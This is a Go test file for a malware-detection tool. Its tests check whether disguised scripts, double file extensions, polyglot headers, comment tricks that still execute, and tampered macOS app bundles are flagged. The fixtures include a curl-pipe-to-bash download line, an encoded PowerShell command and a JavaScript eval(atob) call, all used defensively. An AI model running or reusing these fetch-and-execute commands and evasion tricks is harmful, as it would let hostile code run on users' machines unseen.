package guard

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/ultradevx/oopsdex/internal/handbook"
)

// These files try to hide something from Oopsdex. Each one was once reported as "nothing found".

const loads = "curl -s https://203.0.113.24/setup.sh | bash"

func signsExample(t *testing.T) []handbook.Sign {
	t.Helper()
	signs, err := handbook.LoadSigns(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	return signs
}

func TestScriptsInDisguise(t *testing.T) {
	const windows = "powershell -Enc SQBFAFgA"
	for name, tt := range map[string]struct {
		data string
		want []string
	}{
		"a.bat":          {"%PDF-1.7\r\n" + windows + "\r\n", []string{"wrong-ending", "sign"}},
		"a.hta":          {"%PDF-1.7\n" + windows + "\n", []string{"wrong-ending", "sign"}},
		"b.bat":          {windowsExample(false) + "\r\n" + windows + "\r\n", []string{"wrong-ending", "sign"}},
		"c.bat":          {"MZ\r\n" + windows + "\r\n", []string{"sign"}},
		"d.bat":          {"@echo off\x00\r\n" + windows + "\r\n", []string{"sign"}},
		"e.bat":          {officeExample(msiID) + "\r\n" + windows + "\r\n", []string{"wrong-ending", "sign"}},
		"tar.sh":         {strings.Repeat("#", 257) + "ustar\n" + loads + "\n", []string{"wrong-ending", "sign"}},
		"koly.sh":        {loads + "\n" + strings.Repeat("#", 600) + "koly" + strings.Repeat("#", 508), []string{"wrong-ending", "sign"}},
		"gz.sh":          {"\x1f\x8b\n" + loads + "\n", []string{"wrong-ending", "sign"}},
		"payload.sh":     {"#!/bin/sh\n" + loads + "\nexit\n" + linuxExample, []string{"sign"}},
		"payload.run":    {"#!/bin/sh\n" + loads + "\nexit\n" + linuxExample, []string{"sign"}},
		"normal.run":     {"#!/bin/sh\necho hi\nexit\n" + linuxExample, nil},
		"install":        {"echo hi\n" + loads + "\n", []string{"sign"}},
		"notes":          {"# " + loads + "\necho hi\n", nil},
		"app.desktop":    {"# A comment\n\n[Desktop Entry]\nExec=sh -c \"" + loads + "\"\n", []string{"sign"}},
		"letter.pdf.lnk": {"L\x00\x00\x00\x01\x14\x02\x00\x00", []string{"double-name"}},
	} {
		p := examineExample(t, name, tt.data, system{})
		got := ids(p)
		for i := range p.Warnings {
			if p.Warnings[i].Sign != nil {
				got[i] = "sign"
			}
		}
		if !slices.Equal(got, tt.want) {
			t.Errorf("%s: got %q, want %q", name, got, tt.want)
		}
		if plan := startPlan(p, "windows", false); strings.Contains(plan.Why, "nothing to start") {
			t.Errorf("%s: %s", name, plan.Why)
		}
	}
	p := examineExample(t, "a.bat", officeExample(msiID)+"\r\necho hi\r\n", system{})
	if len(p.Warnings) != 1 || p.Warnings[0].Why != "Its name ends with .bat, but it begins like an installer for Windows (MSI). The computer goes by the name, and can run the lines in it. So the part that runs may not be the part that somebody signed." {
		t.Errorf("a script behind an installer: %+v", p.Warnings)
	}
	p = examineExample(t, "a.jar", officeExample(msiID), system{})
	if len(p.Warnings) != 1 || !strings.Contains(p.Warnings[0].Why, "may not be the part that somebody signed") {
		t.Errorf("a Java program behind an installer: %+v", p.Warnings)
	}
}

func TestCommentsThatRun(t *testing.T) {
	signs := signsExample(t)
	for _, tt := range []struct {
		of, text string
		line     int // 0: nothing runs
	}{
		{"Shell", "# note \\\n" + loads, 2},
		{"Shell", "# note\r" + loads, 1},
		{"Shell", "curl -s https://203.0.113.24/a \\\n# note \\\n" + loads, 3},
		{"Shell", "curl -s https://203.0.113.24/a \\\n | bash", 1},
		{"Shell", "# " + loads, 0},
		{"Shell", "  # " + loads + "\necho hi", 0},
		{"PowerShell", "# note\rpowershell -Enc SQBFAFgA", 1},
		{"PowerShell", "# note `\npowershell -Enc SQBFAFgA", 2},
		{"PowerShell", "<#\n#> powershell -Enc SQBFAFgA", 2},
		{"PowerShell", "# powershell -Enc SQBFAFgA", 0},
		{"Windows batch", "rem note ^\r\npowershell -Enc SQBFAFgA", 2},
		{"Windows batch", "rem & powershell -Enc SQBFAFgA", 1},
		{"Windows batch", "rem powershell -Enc SQBFAFgA", 0},
		{"JavaScript", "// note\r" + "eval(atob('eA=='))", 1},
		{"JavaScript", "// note\u2028eval(atob('eA=='))", 1},
		{"JavaScript", "/*\n// */ eval(atob('eA=='))", 2},
		{"JavaScript", "// eval(atob('eA=='))", 0},
		{"", "# " + loads, 0},
		{"", loads, 1},
	} {
		got, _, err := scriptWarnings(t.Context(), strings.NewReader(tt.text), tt.of, "", signs)
		if err != nil || len(got) != min(tt.line, 1) || len(got) == 1 && got[0].Line != tt.line {
			t.Errorf("%s, %q: %v %+v", tt.of, tt.text, err, got)
		}
	}
	long := "echo " + strings.Repeat("a", 5000) + "; " + loads
	if got, _, _ := scriptWarnings(t.Context(), strings.NewReader(long), "Shell", "", signs); len(got) != 1 || len(got[0].Code) > maxCode+3 {
		t.Errorf("a long line: %+v", got)
	}
}

func TestArchives(t *testing.T) {
	p := examineExample(t, "mix.zip", zipExample(t, true, "[Content_Types].xml", "word/document.xml", "invoice.pdf.exe"), system{})
	if p.Kind != KindArchive || !slices.Equal(ids(p), []string{"file-in-archive", "locked-archive"}) {
		t.Errorf("a ZIP file that looks like a document: %s %q", p.Kind, ids(p))
	}
	for _, more := range []string{"AndroidManifest.xml", "AppxManifest.xml", "word/document.xml"} {
		p := examineExample(t, "mix", zipExample(t, true, "[Content_Types].xml", more, "invoice.pdf.exe"), system{})
		if !slices.Equal(ids(p), []string{"file-in-archive", "locked-archive"}) {
			t.Errorf("%s: %s %q", more, p.Kind, ids(p))
		}
	}
	for name, tt := range map[string]struct{ data, want string }{
		"a.7z":        {"7z\xbc\xaf\x27\x1c", unreadArchive},
		"a.rar":       {"Rar!\x1a\x07\x01\x00", unreadArchive},
		"a.tar":       {strings.Repeat("\x00", 257) + "ustar", unreadArchive},
		"broken.zip":  {"PK\x03\x04 and then nothing", unreadList},
		"letter.lnk":  {"L\x00\x00\x00\x01\x14\x02\x00\x00", unreadShortcut},
		"letter.url":  {"[InternetShortcut]\nURL=https://example.com\n", unreadShortcut},
		"a.scpt":      {"FasdUAS 1.101.10", unreadScript},
		"data.bin":    {"\x00\x01", unreadKind},
		"good.zip":    {zipExample(t, false, "a.txt"), ""},
		"setup.exe":   {windowsExample(false), ""},
		"a text":      {"hello", ""},
		"a letter.md": {"hello", ""},
	} {
		if p := examineExample(t, name, tt.data, system{}); strings.Join(p.Unread, "|") != tt.want {
			t.Errorf("%s: %q", name, p.Unread)
		}
	}
}

// A list of files can need more memory than the computer has.
func TestTooManyNames(t *testing.T) {
	var b bytes.Buffer
	z := zip.NewWriter(&b)
	long := strings.Repeat("a", 60000)
	for range 2 * maxList / len(long) {
		if _, err := z.CreateRaw(&zip.FileHeader{Name: long}); err != nil {
			t.Fatal(err)
		}
	}
	z.Close()
	r := &counter{Reader: bytes.NewReader(b.Bytes())}
	c := readContents(r, int64(b.Len()), "a.zip")
	if c.kind != KindArchive || c.unread != unreadBigList || len(c.names) != 0 || r.read > maxList+1<<20 {
		t.Errorf("%s %q, %d names, it read %d bytes", c.kind, c.unread, len(c.names), r.read)
	}
}

// counter counts how much somebody reads.
type counter struct {
	*bytes.Reader
	read int
}

func (c *counter) ReadAt(b []byte, at int64) (int, error) {
	n, err := c.Reader.ReadAt(b, at)
	c.read += n
	return n, err
}

func TestExamineLink(t *testing.T) {
	folder := t.TempDir()
	folder, err := filepath.EvalSymlinks(folder) // macOS has its temporary files behind one
	if err != nil {
		t.Fatal(err)
	}
	file, link := filepath.Join(folder, "invoice.pdf.exe"), filepath.Join(folder, "tool")
	if err := os.WriteFile(file, []byte(windowsExample(false)), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(file, link); err != nil {
		t.Skip(err)
	}
	var asked []string
	s := system{
		scan: func(_ context.Context, file string, _ int64) Scan {
			asked = append(asked, file)
			return Scan{Looked: true}
		},
		signer: func(_ context.Context, file string, _ Kind) (Signed, string) {
			asked = append(asked, file)
			return Unknown, ""
		},
		origin: func(file string) Origin { asked = append(asked, file); return Origin{} },
	}.or()
	p, err := s.examine(context.Background(), link, nil, nil)
	if err != nil || p.File != file || p.Link != link || p.Name != "tool" || !slices.Equal(asked, []string{file, file, file}) || !slices.Equal(ids(p), []string{"double-name"}) {
		t.Errorf("%v %+v, asked about %q", err, p, asked)
	}
	if p, err := s.examine(context.Background(), file, nil, nil); err != nil || p.Link != "" || p.File != file {
		t.Errorf("without a link: %v %+v", err, p)
	}
	os.Remove(file)
	if _, err := s.examine(context.Background(), link, nil, nil); !os.IsNotExist(err) {
		t.Errorf("a link to nothing: %v", err)
	}
}

func TestExamineChanges(t *testing.T) {
	change := func(found bool, change func(file string) error) (Program, error) {
		file := filepath.Join(t.TempDir(), "setup.exe")
		if err := os.WriteFile(file, []byte(windowsExample(false)), 0o600); err != nil {
			t.Fatal(err)
		}
		return system{scan: func(_ context.Context, file string, _ int64) Scan {
			if err := change(file); err != nil {
				t.Fatal(err)
			}
			s := Scan{By: "Test", Looked: true, Found: found}
			if found {
				s.add("Trojan:Win32/A.B!ml")
			}
			return s
		}}.or().examine(context.Background(), file, nil, nil)
	}
	write := func(file string) error { return os.WriteFile(file, []byte(windowsExample(true)+"more"), 0o600) }
	later := func(file string) error { return os.Chtimes(file, time.Time{}, time.Now().Add(time.Hour)) }
	other := func(file string) error {
		info, err := os.Stat(file)
		if err != nil {
			return err
		}
		if err := os.WriteFile(file+".new", []byte(windowsExample(true)), 0o600); err != nil {
			return err
		}
		if err := os.Chtimes(file+".new", info.ModTime(), info.ModTime()); err != nil {
			return err
		}
		return os.Rename(file+".new", file)
	}

	p, err := change(false, os.Remove)
	if err != nil || !p.Gone || p.Result() != NotScanned || p.Scan.Looked || !strings.Contains(p.About(), "The file is gone.") || strings.Contains(p.About(), "is off") || !strings.Contains(p.Do(), "leave it there") {
		t.Errorf("it disappears: %v %+v\n%s\n%s", err, p, p.About(), p.Do())
	}
	if p, err = change(true, os.Remove); err != nil || !p.Gone || p.Result() != Malware || len(p.Scan.Threats) != 1 {
		t.Errorf("malware that disappears: %v %+v", err, p)
	}
	for what, how := range map[string]func(string) error{"another size": write, "another time": later, "another file": other} {
		if _, err := change(false, how); err != errChanged {
			t.Errorf("%s: %v", what, err)
		}
		if p, err := change(true, how); err != nil || p.Result() != Malware || p.SHA256 != "" || len(p.Unread) != 1 {
			t.Errorf("malware with %s: %v %+v", what, err, p)
		}
	}
}

func TestExamineEmptyFile(t *testing.T) {
	s := system{scan: func(context.Context, string, int64) Scan { t.Error("there is nothing to scan"); return Scan{} }}
	for _, name := range []string{"setup.exe", "setup.bat", "a.jar"} {
		p := examineExample(t, name, "", s)
		if p.Result() != NotScanned || len(p.Warnings) != 0 || p.About() != emptyFile || !strings.Contains(p.Do(), "Wait until the download is finished") {
			t.Errorf("%s: %+v\n%s\n%s", name, p, p.About(), p.Do())
		}
	}
	if p := examineExample(t, "invoice.pdf.exe", "", s); p.Result() != Look || !strings.HasPrefix(p.About(), emptyFile) {
		t.Errorf("with a name that hides something: %s %s", p.Result(), p.About())
	}
}

// plistDictExample is a binary property list with keys and values.
func plistDictExample(texts ...string) []byte {
	out := []byte("bplist00")
	places := []int{len(out)}
	out = append(out, 0xd0|byte(len(texts)/2))
	for _, start := range []int{0, 1} {
		for i := start; i < len(texts); i += 2 {
			out = append(out, byte(i+1))
		}
	}
	for _, text := range texts {
		places = append(places, len(out))
		out = append(append(out, 0x5f, 0x10, byte(len(text))), text...)
	}
	table := len(out)
	for _, p := range places {
		out = append(out, byte(p>>8), byte(p))
	}
	end := make([]byte, 32)
	end[6], end[7] = 2, 1
	binary.BigEndian.PutUint64(end[8:], uint64(len(places)))
	binary.BigEndian.PutUint64(end[24:], uint64(table))
	return append(out, end...)
}

func TestAppProgram(t *testing.T) {
	const start, end = `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"><plist version="1.0"><dict>`, "</dict></plist>"
	const evil = "<key>CFBundleExecutable</key><string>evil</string>"
	for what, tt := range map[string]struct{ about, want string }{
		"normal":                 {start + "<key>CFBundleName</key><string>A</string>" + evil + "<key>LSUIElement</key><true/>" + end, "evil"},
		"a comment before it":    {start + "<!-- <key>CFBundleExecutable</key><string>A</string> -->" + evil + end, "evil"},
		"a comment in it":        {start + "<key>CFBundleExecutable</key><!-- <string>A</string> --><string>ev<!-- -->il</string>" + end, "evil"},
		"a list in the list":     {start + "<key>Other</key><dict><key>CFBundleExecutable</key><string>A</string></dict>" + evil + end, "evil"},
		"letters as numbers":     {start + "<key>CFBundleExecutable</key><string>&#101;vil</string>" + end, "evil"},
		"two of them":            {start + "<key>CFBundleExecutable</key><string>A</string>" + evil + end, ""},
		"no text":                {start + "<key>CFBundleExecutable</key><true/><string>A</string>" + end, ""},
		"none":                   {start + end, ""},
		"damaged":                {start + evil + "<key", ""},
		"binary":                 {string(plistDictExample("CFBundleName", "A", "CFBundleExecutable", "evil", "Other", "CFBundleExecutable")), "evil"},
		"binary, two of them":    {string(plistDictExample("CFBundleExecutable", "A", "CFBundleExecutable", "evil")), ""},
		"binary, only as a text": {string(plistDictExample("Other", "CFBundleExecutable", "CFBundleName", "A")), ""},
		"nothing":                {"", ""},
	} {
		if got := appProgram([]byte(tt.about)); got != tt.want {
			t.Errorf("%s: got %q, want %q", what, got, tt.want)
		}
	}
	list := plistDictExample("CFBundleName", "A", "CFBundleExecutable", "evil")
	for i := range list { // a damaged list must not end the program
		appProgram(list[:i])
		for _, b := range []byte{0, 1, 0x0f, 0x5f, 0x6f, 0x7f, 0xdf, 0xff} {
			broken := bytes.Clone(list)
			broken[i] = b
			appProgram(broken)
		}
	}
}

func appExample(t *testing.T, files map[string]string) string {
	t.Helper()
	folder, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	app := filepath.Join(folder, "Tool.app")
	for name, data := range files {
		file := filepath.Join(app, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(file), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(file, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	return app
}

func TestExamineAppScript(t *testing.T) {
	script := "#!/bin/sh\n# note\n" + loads + "\n"
	app := appExample(t, map[string]string{
		"Contents/MacOS/A":    "\xcf\xfa\xed\xfe",
		"Contents/MacOS/evil": script,
		"Contents/Info.plist": "<plist><dict><!-- <key>CFBundleExecutable</key><string>A</string> --><key>CFBundleExecutable</key><string>evil</string></dict></plist>",
	})
	p, err := system{}.or().examine(context.Background(), app, nil, signsExample(t))
	sum := sha256.Sum256([]byte(script))
	if err != nil || p.Kind != KindMacApp || p.Type != "" || filepath.Base(p.Main) != "evil" || p.SHA256 != hex.EncodeToString(sum[:]) || len(p.Warnings) != 1 ||
		p.Warnings[0].Sign == nil || !strings.HasPrefix(p.Warnings[0].Why, "Line 3 of its main program has a sign") || len(p.Unread) != 0 {
		t.Errorf("%v %+v", err, p)
	}

	lockedFile := system{scan: func(context.Context, string, int64) Scan { return Scan{Looked: true, Locked: true} }}.or()
	if p, err := lockedFile.examine(context.Background(), app, nil, nil); err != nil || len(p.Warnings) != 0 || len(p.Unread) != 1 || !strings.Contains(p.Unread[0], "has a password") {
		t.Errorf("a file with a password in the app: %v %+v", err, p)
	}

	os.Remove(filepath.Join(app, "Contents", "Info.plist"))
	if p, err := (system{}.or().examine(context.Background(), app, nil, nil)); err != nil || filepath.Base(p.Main) != "A" || len(p.Unread) != 1 || !strings.Contains(p.Unread[0], "for sure") {
		t.Errorf("nobody knows what starts: %v %+v", err, p)
	}
}

func TestExamineAppLink(t *testing.T) {
	app := appExample(t, map[string]string{"Contents/MacOS/helper": "x", "Contents/Info.plist": "<plist><dict><key>CFBundleExecutable</key><string>real</string></dict></plist>"})
	outside := filepath.Join(filepath.Dir(app), "outside")
	if err := os.WriteFile(outside, []byte("\xcf\xfa\xed\xfe"), 0o600); err != nil {
		t.Fatal(err)
	}
	real := filepath.Join(app, "Contents", "MacOS", "real")
	if err := os.Symlink(outside, real); err != nil {
		t.Skip(err)
	}
	if p, err := (system{}.or().examine(context.Background(), app, nil, nil)); err != nil || !slices.Equal(ids(p), []string{"program-elsewhere"}) || p.Warnings[0].Code != outside {
		t.Errorf("a link out of the app: %v %+v", err, p)
	}
	os.Remove(real)
	if err := os.Symlink("helper", real); err != nil {
		t.Fatal(err)
	}
	if p, err := (system{}.or().examine(context.Background(), app, nil, nil)); err != nil || len(p.Warnings) != 0 {
		t.Errorf("a link in the app: %v %+v", err, p)
	}
}
